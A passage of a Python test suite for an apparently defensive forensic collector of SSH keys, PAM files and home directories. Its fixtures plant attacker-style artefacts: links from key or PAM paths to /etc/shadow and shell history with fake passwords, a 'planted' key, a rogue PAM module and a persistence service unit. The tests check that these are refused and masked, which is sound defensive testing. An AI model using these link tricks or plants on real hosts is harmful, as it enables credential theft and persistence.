        self.write("etc/ssh/sshd_config", b"")
        self.write("srv/keys", f"ssh-ed25519 {ED25519} planted\n".encode())
        Path(self.root, "home/jch/.ssh").mkdir(parents=True)
        os.symlink("../../../srv/keys", Path(self.root, "home/jch/.ssh/authorized_keys"))
        records = collect(self.root, ["ssh"])
        (key,) = self.keys(records)
        self.assertEqual((key["resolved"], key["comment"]), ("/srv/keys", "planted"))
        (facts,) = records_named(records, "authorized_keys_file")
        self.assertEqual(facts["resolved"], "/srv/keys")

    def test_key_file_linked_to_a_protected_file_is_refused(self):
        self.write("etc/ssh/sshd_config", b"")
        self.write("etc/shadow", ("jch:" + SHA512_HASH + ":20000:0:99999:7:::\n").encode())
        history = f'command="mysql -pS3cret" ssh-ed25519 {ED25519} from history\n'
        self.write("home/jch/.bash_history", history.encode())
        os.makedirs(Path(self.root, "root/.ssh"))
        os.symlink("../../etc/shadow", Path(self.root, "root/.ssh/authorized_keys"))
        os.makedirs(Path(self.root, "home/jch/.ssh"))
        os.symlink("../.bash_history", Path(self.root, "home/jch/.ssh/authorized_keys"))
        out = io.BytesIO()
        load_collector(self.root).main(settings(["ssh"]), out=out)
        raw = gzip.decompress(out.getvalue())
        for secret in (b"saltsalt", b"from history", b"mysql"):
            self.assertNotIn(secret, raw)
        records = [json.loads(line) for line in raw.splitlines()]
        self.assertEqual(self.keys(records), [])
        refused = {r["path"] for r in records_named(records, "unreadable_file")}
        self.assertEqual(refused, {"/etc/shadow", "/home/jch/.bash_history"})

    def test_cut_off_key_file_drops_its_unfinished_line(self):
        self.write("etc/ssh/sshd_config", b"")
        first = f"ssh-ed25519 {ED25519} first\n".encode()
        second = f'ssh-ed25519 {ED25519} password="two words"\n'.encode()
        self.write("home/jch/.ssh/authorized_keys", first + second)
        collector = load_collector(self.root)
        collector.MAX_KEY_FILE_BYTES = len(first) + len(second) - 8  # inside the quotes
        out = io.BytesIO()
        collector.main(settings(["ssh"]), out=out)
        raw = gzip.decompress(out.getvalue())
        self.assertNotIn(b"two", raw)
        records = [json.loads(line) for line in raw.splitlines()]
        self.assertEqual([k["comment"] for k in self.keys(records)], ["first"])
        self.assertTrue(records_named(records, "authorized_keys_file")[0]["truncated"])

    def test_directives_past_the_search_limit_are_a_recorded_gap(self):
        self.write("etc/ssh/sshd_config", b"# padding\n" * 20 + b"AuthorizedKeysFile none\n")
        collector = load_collector(self.root)
        collector.CONFIG_FILE_BYTES = 50
        out = io.BytesIO()
        collector.main(settings(["ssh"]), out=out)
        records = [json.loads(line) for line in gzip.decompress(out.getvalue()).splitlines()]
        (gap,) = records_named(records, "directives_incomplete")
        self.assertEqual((gap["path"], gap["searched_bytes"]), ("/etc/ssh/sshd_config", 50))

    def test_dangling_link_is_described(self):
        self.write("etc/ssh/sshd_config", b"")
        Path(self.root, "home/jch/.ssh").mkdir(parents=True)
        os.symlink("../../../nowhere", Path(self.root, "home/jch/.ssh/authorized_keys"))
        records = collect(self.root, ["ssh"])
        self.assertEqual(self.keys(records), [])
        (unreadable,) = records_named(records, "unreadable_file")
        self.assertEqual(unreadable["path"], "/nowhere")


class PamTests(FixtureRoot):
    def test_config_and_module_directories(self):
        self.write("etc/pam.d/sshd", b"auth include password-auth\n")
        self.write("etc/authselect/password-auth", b"auth required pam_unix.so\n")
        os.symlink("../authselect/password-auth", Path(self.root, "etc/pam.d/password-auth"))
        module = self.write("usr/lib64/security/pam_unix.so", b"\x7fELF fake module")
        self.write("usr/lib64/security/pam_evil.so", b"\x7fELF added")
        os.symlink("usr/lib64", Path(self.root, "lib64"))  # merged /usr: one directory
        records = collect(self.root, ["pam"])
        self.assertEqual(
            sorted(sources(records)), ["/etc/authselect/password-auth", "/etc/pam.d/sshd"]
        )
        files = {f["path"]: f for f in records_named(records, "module_file")}
        self.assertEqual(
            sorted(files),
            [
                "/usr/lib64/security",
                "/usr/lib64/security/pam_evil.so",
                "/usr/lib64/security/pam_unix.so",
            ],
        )
        expected = hashlib.sha256(module.read_bytes()).hexdigest()
        self.assertEqual(files["/usr/lib64/security/pam_unix.so"]["sha256"], expected)
        self.assertEqual(len(records_named(records, "walk_summary")), 1)

    def test_authselect_s_settings_are_sent_with_the_pam_files(self):
        # #250: the profile and features authselect makes the PAM files from.
        self.write("etc/pam.d/sshd", b"auth include password-auth\n")
        self.write("etc/authselect/authselect.conf", b"sssd\nwith-faillock\n")
        records = collect(self.root, ["pam"])
        self.assertIn("/etc/authselect/authselect.conf", sources(records))
        self.assertEqual(records[-1]["modules"]["pam"]["status"], "ok")

    def test_a_pam_d_link_loop_is_recorded_under_the_services_own_path(self):
        self.write("etc/pam.d/sshd", b"auth include password-auth\n")
        os.symlink("loop-b", Path(self.root, "etc/pam.d/loop-a"))
        os.symlink("loop-a", Path(self.root, "etc/pam.d/loop-b"))
        records = collect(self.root, ["pam"])
        refused = {r["data"]["path"] for r in named(records, "not_examined")}
        self.assertTrue({"/etc/pam.d/loop-a", "/etc/pam.d/loop-b"} <= refused, refused)

    def test_a_hard_linked_or_fifo_pam_d_file_is_recorded_unread(self):
        self.write("etc/pam.d/sshd", b"auth sufficient pam_permit.so\n")
        os.link(Path(self.root, "etc/pam.d/sshd"), Path(self.root, "etc/sshd-copy"))
        os.mkfifo(Path(self.root, "etc/pam.d/login"))
        records = collect(self.root, ["pam"])
        unread = {r["data"]["path"] for r in named(records, "unreadable_file")}
        self.assertTrue({"/etc/pam.d/sshd", "/etc/pam.d/login"} <= unread, unread)
        self.assertNotIn("/etc/pam.d/sshd", sources(records))

    def test_pam_s_vendor_folders_are_read_and_said_looked_in(self):
        # Linux-PAM reads a service or stack /etc/pam.d lacks from /usr/lib/pam.d (and
        # openSUSE's /usr/etc/pam.d): read as /etc/pam.d's are, each folder said looked in.
        self.write("etc/pam.d/sshd", b"auth include password-auth\n")
        self.write("usr/lib/pam.d/systemd-user", b"account include system-auth\n")
        records = collect(self.root, ["pam"])
        self.assertIn("/usr/lib/pam.d/systemd-user", sources(records))
        looked = {r["data"]["path"]: r["data"]["present"] for r in named(records, "vendor_dir")}
        self.assertEqual(looked, {"/usr/lib/pam.d": True, "/usr/etc/pam.d": False})
        self.assertEqual(records[-1]["modules"]["pam"]["status"], "ok")

    def test_a_vendor_pam_folder_that_is_a_link_is_refused_and_said(self):
        self.write("etc/pam.d/sshd", b"auth include password-auth\n")
        self.write("srv/elsewhere/sshd", b"auth sufficient pam_permit.so\n")
        Path(self.root, "usr/lib").mkdir(parents=True)
        os.symlink("/srv/elsewhere", Path(self.root, "usr/lib/pam.d"))
        records = collect(self.root, ["pam"])
        self.assertNotIn("/srv/elsewhere/sshd", sources(records))
        refused = {r["data"]["path"] for r in named(records, "not_examined")}
        self.assertIn("/usr/lib/pam.d", refused)
        looked = {r["data"]["path"]: r["data"]["present"] for r in named(records, "vendor_dir")}
        self.assertIsNone(looked["/usr/lib/pam.d"])

    def test_usr_etc_pam_d_isnt_read_on_ostree_and_says_so(self):
        self.write("etc/pam.d/sshd", b"auth include password-auth\n")
        self.write("usr/etc/pam.d/sshd", b"auth include password-auth\n")
        self.write("run/ostree-booted", b"")
        records = collect(self.root, ["pam"])
        self.assertNotIn("/usr/etc/pam.d/sshd", sources(records))
        [skipped] = [r for r in named(records, "vendor_dir")
                     if r["data"]["path"] == "/usr/etc/pam.d"]  # fmt: skip
        self.assertTrue(skipped["data"]["ostree"])

    def test_config_owners_are_sent_for_pam_s_vendor_folders(self):
        collector = load_collector(self.root)
        _, prefixes = collector._config_owner_places({})
        self.assertIn("/usr/lib/pam.d/", prefixes)
        self.assertIn("/usr/etc/pam.d/", prefixes)

    def test_a_linked_pam_d_folder_says_where_it_really_is(self):
        self.write("etc/pam.real/sshd", b"auth sufficient pam_permit.so\n")
        os.link(Path(self.root, "etc/pam.real/sshd"), Path(self.root, "etc/sshd-copy"))
        os.symlink("pam.real", Path(self.root, "etc/pam.d"))
        records = collect(self.root, ["pam"])
        [listing] = [r for r in named(records, "config_dir") if r["data"]["path"] == "/etc/pam.d"]
        self.assertEqual(listing["data"]["resolved"], "/etc/pam.real")
        unread = {r["data"]["path"] for r in named(records, "unreadable_file")}
        self.assertIn("/etc/pam.real/sshd", unread)

    def test_the_operators_user_nsswitch_conf_is_sent_with_its_maps(self):
        # P.5b: authselect merges it into nsswitch.conf; its database lines, a commented-out
        # one too, are sent as they are, and PAM's record says whether it was there.
        self.write("etc/pam.d/sshd", b"auth include password-auth\n")
        self.write("etc/authselect/authselect.conf", b"sssd\n")
        text = b"# passwd:    db files\npasswd: files\nhosts: files dns # password=x\n"
        self.write("etc/authselect/user-nsswitch.conf", text)
        records = collect(self.root, ["pam"])
        sent = sources(records)["/etc/authselect/user-nsswitch.conf"][1]
        self.assertEqual(sent, text.replace(b"password=x", b"password=[MASKED:password]"))
        [listing] = [r for r in named(records, "config_dir") if r["data"]["path"] == "/etc/pam.d"]
        self.assertIs(listing["data"]["user_nsswitch"], True)
        os.unlink(Path(self.root, "etc/authselect/user-nsswitch.conf"))
        records = collect(self.root, ["pam"])
        [listing] = [r for r in named(records, "config_dir") if r["data"]["path"] == "/etc/pam.d"]
        self.assertIs(listing["data"]["user_nsswitch"], False)

    def test_a_module_whose_name_isnt_utf8_is_reported_not_a_crash(self):
        # Root could otherwise stop the PAM listing (and hide what comes after) with one file.
        self.write("usr/lib64/security/pam_unix.so", b"\x7fELF")
        directory = os.path.join(os.fsencode(self.root), b"usr/lib64/security")
        with open(os.path.join(directory, b"pam_\xff.so"), "wb") as handle:
            handle.write(b"\x7fELF hidden")
        os.makedirs(Path(self.root, "etc/pam.d"))
        with open(os.path.join(os.fsencode(self.root), b"etc/pam.d/odd\xfe"), "wb") as handle:
            handle.write(b"auth required pam_\xff.so\n")
        records = collect(self.root, ["pam"])
        files = {f["path"]: f for f in records_named(records, "module_file")}
        self.assertIn("/usr/lib64/security/pam_\\xff.so", files)
        self.assertIn("/usr/lib64/security/pam_unix.so", files)
        self.assertEqual(
            files["/usr/lib64/security/pam_\\xff.so"]["sha256"],
            hashlib.sha256(b"\x7fELF hidden").hexdigest(),
        )
        self.assertEqual(records[-1]["modules"]["pam"]["status"], "ok")

    def test_a_twin_spelled_with_a_backslash_is_its_own_entry(self):
        # A literal "pam_\\xff.so" must never pass for a file named with the byte 0xff.
        directory = os.path.join(os.fsencode(self.root), b"usr/lib64/security")
        os.makedirs(directory)
        for name, body in ((b"pam_\\xff.so", b"decoy"), (b"pam_\xff.so", b"\x7fELF real")):
            with open(os.path.join(directory, name), "wb") as handle:
                handle.write(body)
        records = collect(self.root, ["pam"])
        files = {f["path"]: f for f in records_named(records, "module_file")}
        self.assertEqual(
            files["/usr/lib64/security/pam_\\xff.so"]["sha256"],
            hashlib.sha256(b"\x7fELF real").hexdigest(),
        )
        self.assertEqual(
            files["/usr/lib64/security/pam_\\\\xff.so"]["sha256"],
            hashlib.sha256(b"decoy").hexdigest(),
        )

    def test_linked_module_directory_is_walked_once_at_its_target(self):
        self.write("usr/lib/security/pam_unix.so", b"\x7fELF")
        Path(self.root, "usr/lib64").mkdir(parents=True)
        os.symlink("../lib/security", Path(self.root, "usr/lib64/security"))
        records = collect(self.root, ["pam"])
        files = [f["path"] for f in records_named(records, "module_file")]
        self.assertEqual(files, ["/usr/lib/security", "/usr/lib/security/pam_unix.so"])

    def test_a_module_directory_that_leads_elsewhere_is_said(self):
        # #226: a link to another module directory is fine; one elsewhere is said.
        self.write("var/tmp/x/pam_unix.so", b"\x7fELF")
        Path(self.root, "usr/lib64").mkdir(parents=True)
        os.symlink("/var/tmp/x", Path(self.root, "usr/lib64/security"))
        records = collect(self.root, ["pam"])
        self.assertEqual(
            records_named(records, "module_dir_elsewhere"),
            [{"path": "/usr/lib64/security", "target": "/var/tmp/x"}],
        )

    def test_config_links_never_carry_protected_files(self):
        self.write("etc/passwd", PASSWD.encode())
        self.write("etc/shadow", ("jch:" + SHA512_HASH + ":20000:0:99999:7:::\n").encode())
        self.write("home/jch/.bash_history", b"mysql -uroot -phunter2\n")
        os.makedirs(Path(self.root, "etc/pam.d"))
        os.symlink("../passwd", Path(self.root, "etc/pam.d/accounts"))
        os.symlink("../shadow", Path(self.root, "etc/pam.d/leak"))
        os.link(Path(self.root, "etc/shadow"), Path(self.root, "etc/pam.d/hardlink"))
        os.symlink("../../home/jch/.bash_history", Path(self.root, "etc/pam.d/history"))
        self.write("etc/pam.d/sshd", b"auth required pam_unix.so\n")
        out = io.BytesIO()
        load_collector(self.root).main(settings(["pam"]), out=out)
        raw = gzip.decompress(out.getvalue())
        for secret in (b"saltsalt", b"hunter2"):
            self.assertNotIn(secret, raw)
        records = [json.loads(line) for line in raw.splitlines()]
        self.assertEqual(sorted(sources(records)), ["/etc/pam.d/sshd"])
        refused = [r["path"] for r in records_named(records, "unreadable_file")]
        self.assertEqual(
            sorted(refused),
            ["/etc/pam.d/hardlink", "/etc/passwd", "/etc/shadow", "/home/jch/.bash_history"],
        )
        self.assertNotIn(b"John Example", raw)

    def test_history_in_service_homes_and_aliases_is_refused(self):
        # Apache's home is inside /usr; a hard link under /usr to a user's
        # history, under another name, is refused by inode.
        self.write(
            "etc/passwd",
            b"root:x:0:0:root:/root:/bin/bash\n"
            b"apache:x:48:48::/usr/share/httpd:/sbin/nologin\n"
            b"jch:x:1000:1000::/home/jch:/bin/bash\n",
        )
        self.write("usr/share/httpd/.bash_history", b"CanaryHistory\n")
        self.write("usr/share/httpd/notes", b"CanaryHistory\n")
        self.write("home/jch/.bash_history", b"CanaryHistory\n")
        os.makedirs(Path(self.root, "usr/share/crypto-policies"))
        os.link(
            Path(self.root, "home/jch/.bash_history"),
            Path(self.root, "usr/share/crypto-policies/alias"),
        )
        os.makedirs(Path(self.root, "etc/pam.d"))
        for name, target in (
            ("a", "../../usr/share/httpd/.bash_history"),
            ("b", "../../usr/share/httpd/notes"),
            ("c", "../../usr/share/crypto-policies/alias"),
        ):
            os.symlink(target, Path(self.root, "etc/pam.d", name))
        self.write("etc/pam.d/sshd", b"auth required pam_unix.so\n")
        out = io.BytesIO()
        load_collector(self.root).main(settings(["pam"]), out=out)
        raw = gzip.decompress(out.getvalue())
        self.assertNotIn(b"CanaryHistory", raw)
        records = [json.loads(line) for line in raw.splitlines()]
        self.assertEqual(sorted(sources(records)), ["/etc/pam.d/sshd"])

    def refusal(self, collector, target):
        run, _ = direct_run(collector)
        return run.refusal(target, os.stat(Path(self.root, target.lstrip("/"))))

    def test_runtime_homes_of_service_accounts_stay_readable(self):
        # Ubuntu 22.04: systemd-network, systemd-resolve and systemd-timesync
        # have /run/systemd as home, and /run/systemd/system holds runtime
        # units — evidence the persistence checks must read.
        self.write(
            "etc/passwd",
            b"root:x:0:0:root:/root:/bin/bash\n"
            b"systemd-network:x:100:102::/run/systemd:/usr/sbin/nologin\n"
            b"systemd-resolve:x:101:103::/run/systemd:/usr/sbin/nologin\n"
            b"sshd:x:105:65534::/run/sshd:/usr/sbin/nologin\n"
            b"svc:x:900:900::/usr/local/svc:/bin/bash\n",
        )
        self.write("run/systemd/system/evil.service", b"[Service]\nExecStart=/tmp/x\n")
        self.write("usr/local/svc/notes", b"x\n")
        collector = load_collector(self.root)
        self.assertIsNone(self.refusal(collector, "/run/systemd/system/evil.service"))
        # An account with a login shell keeps its home out, wherever it is.
        self.assertIn("home directory", self.refusal(collector, "/usr/local/svc/notes"))

    def test_service_home_with_history_is_kept_out(self):
        self.write(
            "etc/passwd",
            b"root:x:0:0:root:/root:/bin/bash\napache:x:48:48::/usr/share/httpd:/sbin/nologin\n",
        )
        self.write("usr/share/httpd/notes", b"x\n")
        collector = load_collector(self.root)
        self.assertIsNone(self.refusal(collector, "/usr/share/httpd/notes"))
        # Once a shell has been used as apache, its home is kept out.
        self.write("usr/share/httpd/.bash_history", b"ls\n")
        collector = load_collector(self.root)
        self.assertIn("home directory", self.refusal(collector, "/usr/share/httpd/notes"))

    def test_too_many_pam_files_is_a_recorded_gap(self):
        for name in ("a", "b", "c"):
            self.write("etc/pam.d/" + name, b"auth required pam_unix.so\n")
        collector = load_collector(self.root)
        collector.MAX_DIR_FILES = 2
        out = io.BytesIO()
        collector.main(settings(["pam"]), out=out)
        records = [json.loads(line) for line in gzip.decompress(out.getvalue()).splitlines()]
        (listing,) = records_named(records, "config_dir")
        # Read incrementally: it stops at the limit and says so.
        self.assertEqual((listing["entries"], listing["truncated"]), (2, True))
        self.assertEqual(len(sources(records)), 2)  # the directory's order, cut at the limit


class DomainHomeTests(FixtureRoot):
    """Accounts that log in through NSS (SSSD, LDAP, AD) aren't in /etc/passwd;
    their homes are found on disk."""

    def setUp(self):
        super().setUp()
        self.write("etc/passwd", PASSWD.encode())
        self.write("etc/ssh/sshd_config", b"")
        self.key = f"ssh-ed25519 {ED25519} planted\n".encode()

    def test_keys_in_domain_user_homes_are_listed(self):
        self.write("home/CORP/alice/.ssh/authorized_keys", self.key)  # /home/%d/%u
        self.write("home/bob@corp.example/.ssh/authorized_keys", self.key)  # /home/%u@%d
        self.write("home/CORP/carol/notes.txt", b"not a home\n")
        records = collect(self.root, ["ssh"])
        keys = {k["home"]: k for k in records_named(records, "authorized_key")}
        self.assertEqual(sorted(keys), ["/home/CORP/alice", "/home/bob@corp.example"])
        alice = keys["/home/CORP/alice"]
        self.assertEqual(alice["account"], None)
        self.assertEqual(alice["home_source"], "directory")
        self.assertEqual(alice["owner_uid"], os.getuid())
        self.assertEqual(alice["fingerprint"], ED25519_FP)
        self.assertEqual(records[-1]["modules"]["ssh"]["status"], "ok")

    def test_history_of_unlisted_homes_is_described_and_protected(self):
        self.write("home/CORP/alice/.bash_history", b"mysql -pS3cret\n")
        os.makedirs(Path(self.root, "etc/pam.d"))
        os.symlink("../../home/CORP/alice/.bash_history", Path(self.root, "etc/pam.d/x"))
        out = io.BytesIO()
        load_collector(self.root).main(settings(["accounts", "pam"]), out=out)
        raw = gzip.decompress(out.getvalue())
        self.assertNotIn(b"S3cret", raw)
        records = [json.loads(line) for line in raw.splitlines()]
        (history,) = [
            h for h in records_named(records, "shell_history") if h["path"].startswith("/home/CORP")
        ]
        self.assertEqual(history["home_source"], "directory")
        (homes,) = records_named(records, "homes")
        self.assertEqual(homes["unlisted"], ["/home/CORP/alice"])
        self.assertFalse(homes["truncated"])

    def test_sssd_home_templates_add_roots_and_nothing_else(self):
        self.write(
            "etc/sssd/sssd.conf",
            b"[domain/corp]\noverride_homedir = /srv/homes/%u\n"
            b"ldap_default_authtok = BindPassw0rd\n",
        )
        self.write("srv/homes/dave/.ssh/authorized_keys", self.key)
        out = io.BytesIO()
        load_collector(self.root).main(settings(["accounts", "ssh"]), out=out)
        raw = gzip.decompress(out.getvalue())
        self.assertNotIn(b"BindPassw0rd", raw)
        records = [json.loads(line) for line in raw.splitlines()]
        self.assertIn("/srv/homes", records_named(records, "homes")[0]["roots"])
        self.assertEqual(
            [k["home"] for k in records_named(records, "authorized_key")], ["/srv/homes/dave"]
        )

    def test_per_user_key_files_without_a_local_account(self):
        self.write("etc/ssh/sshd_config", b"AuthorizedKeysFile /etc/ssh/keys/%u\n")
        self.write("etc/ssh/keys/root", self.key)
        self.write("etc/ssh/keys/alice", self.key)
        records = collect(self.root, ["ssh"])
        keys = records_named(records, "authorized_key")
        by_path = {k["path"]: k for k in keys if k["account"] in (None, "root")}
        self.assertEqual(by_path["/etc/ssh/keys/root"]["account"], "root")
        self.assertTrue(by_path["/etc/ssh/keys/alice"]["unattributed"])
        self.assertIsNone(by_path["/etc/ssh/keys/alice"]["account"])

    def test_home_search_is_bounded(self):
        for name in ("a", "b", "c", "d"):
            self.write(f"home/{name}/.ssh/authorized_keys", self.key)
        collector = load_collector(self.root)
        collector.MAX_HOME_ENTRIES = 2
        out = io.BytesIO()
        collector.main(settings(["accounts"]), out=out)
        records = [json.loads(line) for line in gzip.decompress(out.getvalue()).splitlines()]
        (homes,) = records_named(records, "homes")
        self.assertTrue(homes["truncated"])
        self.assertEqual(len(homes["unlisted"]), 2)  # the directory's order, cut at the cap

    def test_linked_home_root_is_searched_and_protected(self):
        # /home -> /srv/homes: the domain user's keys are found there, and a
        # hard link to their history from pam.d is refused.
        self.write("srv/homes/alice/.ssh/authorized_keys", self.key)
        self.write("srv/homes/alice/.bash_history", b"CanaryHistory\n")
        os.symlink("srv/homes", Path(self.root, "home"))
        os.makedirs(Path(self.root, "etc/pam.d"))
        os.link(Path(self.root, "srv/homes/alice/.bash_history"), Path(self.root, "etc/pam.d/leak"))
        out = io.BytesIO()
        load_collector(self.root).main(settings(["ssh", "pam"]), out=out)
        raw = gzip.decompress(out.getvalue())
        self.assertNotIn(b"CanaryHistory", raw)
        records = [json.loads(line) for line in raw.splitlines()]
        (key,) = records_named(records, "authorized_key")
        self.assertEqual(key["home"], "/home/alice")

    def test_cut_short_search_reads_config_only_from_system_locations(self):
        for name in ("a", "b", "c"):
            self.write(f"home/{name}/.bash_history", b"CanaryHistory\n")
        self.write("srv/elsewhere/.bash_history", b"CanaryHistory\n")
        self.write("srv/elsewhere/keys", self.key)
        os.makedirs(Path(self.root, "etc/pam.d"))
        os.symlink("../../srv/elsewhere/.bash_history", Path(self.root, "etc/pam.d/x"))
        self.write("etc/pam.d/sshd", b"auth required pam_unix.so\n")
        self.write("etc/ssh/sshd_config", b"AuthorizedKeysFile /srv/elsewhere/keys .bash_history\n")
        collector = load_collector(self.root)
        collector.MAX_HOME_ENTRIES = 1
        out = io.BytesIO()
        collector.main(settings(["pam", "ssh"]), out=out)
        raw = gzip.decompress(out.getvalue())
        self.assertNotIn(b"CanaryHistory", raw)
        records = [json.loads(line) for line in raw.splitlines()]
        self.assertEqual(sorted(sources(records)), ["/etc/pam.d/sshd", "/etc/ssh/sshd_config"])
        # A key file is still read from wherever sshd reads it.
        keys = [k["path"] for k in records_named(records, "authorized_key")]
        self.assertIn("/srv/elsewhere/keys", keys)

    def test_unreadable_account_list_fails_closed(self):
        self.write("root/.bash_history", b"CanaryHistory\n")
        os.remove(Path(self.root, "etc/passwd"))
        os.makedirs(Path(self.root, "etc/pam.d"))
        os.symlink("../../root/.bash_history", Path(self.root, "etc/pam.d/x"))
        out = io.BytesIO()
        load_collector(self.root).main(settings(["pam"]), out=out)
        self.assertNotIn(b"CanaryHistory", gzip.decompress(out.getvalue()))

    def test_home_like_parent_is_still_searched_below(self):
        self.write("home/CORP/.ssh/authorized_keys", self.key)
        self.write("home/CORP/alice/.ssh/authorized_keys", self.key)
        records = collect(self.root, ["ssh"])
        homes = sorted(k["home"] for k in records_named(records, "authorized_key"))
        self.assertEqual(homes, ["/home/CORP", "/home/CORP/alice"])

    def test_linked_unlisted_home_is_followed(self):
        self.write("srv/alice/.ssh/authorized_keys", self.key)
        Path(self.root, "home").mkdir(exist_ok=True)
        os.symlink("../srv/alice", Path(self.root, "home/alice"))
        records = collect(self.root, ["ssh"])
        (key,) = records_named(records, "authorized_key")
        self.assertEqual((key["home"], key["fingerprint"]), ("/home/alice", ED25519_FP))
        self.assertEqual(key["resolved"], "/srv/alice/.ssh/authorized_keys")

    def test_ssh_records_the_home_search(self):
        records = collect(self.root, ["ssh"])
        self.assertEqual(len(records_named(records, "homes")), 1)

    def test_cut_short_search_fails_closed_for_hard_links(self):
        for name in ("a", "b", "c"):
            self.write(f"home/{name}/.bash_history", b"CanaryHistory\n")
        os.makedirs(Path(self.root, "etc/pam.d"))
        for name in ("a", "b", "c"):
            os.link(
                Path(self.root, f"home/{name}/.bash_history"), Path(self.root, f"etc/pam.d/{name}")
            )
        self.write("etc/pam.d/sshd", b"auth required pam_unix.so\n")
        collector = load_collector(self.root)
        collector.MAX_HOME_ENTRIES = 1
        out = io.BytesIO()
        collector.main(settings(["pam"]), out=out)
        raw = gzip.decompress(out.getvalue())
        self.assertNotIn(b"CanaryHistory", raw)
        records = [json.loads(line) for line in raw.splitlines()]
        self.assertEqual(sorted(sources(records)), ["/etc/pam.d/sshd"])


MOUNTINFO = (
    "22 1 8:1 / / rw - ext4 /dev/sda1 rw\n"
    "40 22 0:40 / /home rw - autofs auto.home rw\n"
    "41 22 0:41 / /mnt/team rw - nfs4 files:/team rw\n"
    "42 40 0:42 / /home/mounted rw - nfs4 files:/home/mounted rw\n"
)


class PrintableTests(FixtureRoot):
    """_printable: bytes that aren't UTF-8 written \\xHH, and different names
    never written the same (collector-protocol.md, "Names that aren't UTF-8")."""

    @staticmethod
    def read_back(text):
        """The protocol's reading rule, written independently of the collector."""
        out, i = bytearray(), 0
        while i < len(text):
            if text[i] == "\\":
                j = i
                while j < len(text) and text[j] == "\\":
                    j += 1
                run, rest = j - i, text[j : j + 3]
                byte = len(rest) == 3 and rest[0] == "x" and rest[1] in "89abcdef"
                byte = byte and rest[2] in "0123456789abcdef"
                if byte and run % 2:
                    out += b"\\" * (run // 2) + bytes([int(rest[1:], 16)])
                    i = j + 3
                elif byte:
                    out += b"\\" * (run // 2)
                    i = j
                else:
                    out += b"\\" * run
                    i = j
            else:
                out += text[i].encode("utf-8")
                i += 1
        return bytes(out)

    def test_every_name_reads_back_and_none_collide(self):
        import itertools

        collector = load_collector(self.root)
        seen = {}
        alphabet = [b"\\", b"x", b"f", b"9", b"\xff", b"\x9f", b"a", b"\xc3"]
        for size in range(1, 6):
            for parts in itertools.product(alphabet, repeat=size):
                name = b"".join(parts)
                text = collector._printable(os.fsdecode(name))
                text.encode("utf-8")  # always sendable
                self.assertEqual(self.read_back(text), name, (name, text))
                self.assertNotIn(text, seen, (name, seen.get(text)))
                seen[text] = name

    def test_a_long_run_of_backslashes_takes_no_time(self):
        # One process argument could otherwise stall the processes module (quadratic regex).
        import time

        collector = load_collector(self.root)
        started = time.monotonic()
        collector._printable("\\x8f" + "\\" * 1_000_000 + "y")
        self.assertLess(time.monotonic() - started, 1.0)

    def test_ordinary_and_systemd_names_are_unchanged(self):
        collector = load_collector(self.root)
        for name in ("/etc/x", "dev-disk-by\\x2duuid-1.swap", "a\\b", "caf\u00e9", "\\x8"):
            self.assertEqual(collector._printable(name), name)
        self.assertEqual(collector._printable("caf\\xc3\\xa9.mount"), "caf\\\\xc3\\\\xa9.mount")
        self.assertEqual(collector._printable("\ud800"), "\\xed\\xa0\\x80")  # from JSON


class MountTests(FixtureRoot):
    """Nothing under an automount point or on a network file system is
    looked inside: that would mount network drives, or could hang."""

    def setUp(self):
        super().setUp()
        self.write(OWN_MOUNTS, MOUNTINFO.encode())
        self.write(
            "etc/passwd",
            b"root:x:0:0:root:/root:/bin/bash\nteam:x:1001:1001::/mnt/team/u:/bin/bash\n",
        )
        self.write("etc/ssh/sshd_config", b"")
        self.key = f"ssh-ed25519 {ED25519}\n".encode()

    def test_a_mount_point_whose_name_isnt_utf8_is_still_guarded(self):
        self.write(
            OWN_MOUNTS,
            MOUNTINFO.encode() + b"43 40 0:43 / /srv/\xff rw - nfs4 f:/x rw\n",
        )
        collector = load_collector(self.root)
        self.assertEqual(collector.mount_risk(os.fsdecode(b"/srv/\xff/x")), "network_filesystem")

    def test_risk_classification(self):
        collector = load_collector(self.root)
        self.assertIsNone(collector.mount_risk("/home"))  # listing autofs itself is safe
        self.assertEqual(collector.mount_risk("/home/alice"), "automount")
        self.assertEqual(collector.mount_risk("/home/mounted/.ssh"), "network_filesystem")
        self.assertEqual(collector.mount_risk("/mnt/team/u"), "network_filesystem")
        self.assertIsNone(collector.mount_risk("/etc/pam.d"))

    def test_homes_on_automount_and_network_mounts_are_not_examined(self):
        self.write("home/alice/.ssh/authorized_keys", self.key)
        self.write("mnt/team/u/.ssh/authorized_keys", self.key)
        records = collect(self.root, ["accounts", "ssh"])
        self.assertEqual(records_named(records, "authorized_key"), [])
        homes = records_named(records, "homes")[0]
        skipped = {(n["path"], n["reason"]) for n in homes["not_examined"]}
        self.assertIn(("/home/alice", "automount"), skipped)
        self.assertIn(("/mnt/team/u", "network_filesystem"), skipped)
        self.assertEqual(records[-1]["status"], "complete")

    def test_every_file_system_access_is_guarded(self):
        # path() is where every lookup goes: it refuses anything that would
        # look inside an automounted folder or a network drive, however the
        # path is spelled, and leaves everything else alone.
        os.makedirs(Path(self.root, "srv"))
        os.symlink("../home", Path(self.root, "srv/homes"))
        os.symlink("../mnt/team", Path(self.root, "srv/team"))
        collector = load_collector(self.root)
        for unsafe, reason in (
            ("/home/alice/.ssh", "automount"),
            ("/srv/homes/alice/.ssh", "automount"),
            ("/srv/team/x", "network_filesystem"),
            ("/mnt/team", "network_filesystem"),
        ):
            with self.assertRaises(collector.UnsafePath) as caught:
                collector.path(unsafe)
            self.assertEqual(caught.exception.reason, reason, unsafe)
        for safe in ("/home", "/srv/homes", "/etc/pam.d/sshd", "/proc/self/mountinfo"):
            self.assertEqual(collector.path(safe), os.path.join(self.root, safe.lstrip("/")))

    def test_final_link_onto_a_network_drive_is_refused(self):
        os.makedirs(Path(self.root, "srv"))
        os.symlink("../mnt/team", Path(self.root, "srv/conf"))
        self.write("mnt/team/x.conf", b"PermitRootLogin yes\n")
        collector = load_collector(self.root)
        with self.assertRaises(collector.UnsafePath):
            collector.path("/srv/conf")  # listing it would follow the link
        self.write("etc/ssh/sshd_config", b"Include /srv/conf/*.conf\n")
        records = collect(self.root, ["ssh"])
        self.assertEqual(sorted(sources(records)), ["/etc/ssh/sshd_config"])
        self.assertIn(("/srv/conf", "network_filesystem"), self.gaps(records))

    def test_one_refused_include_does_not_cost_its_siblings(self):
        self.write(
            OWN_MOUNTS,
            (
                MOUNTINFO + "50 22 0:50 / /etc/ssh/sshd_config.d/10-remote.conf rw - nfs4 f:/x rw\n"
            ).encode(),
        )
        self.write("etc/ssh/sshd_config", b"Include /etc/ssh/sshd_config.d/*.conf\n")
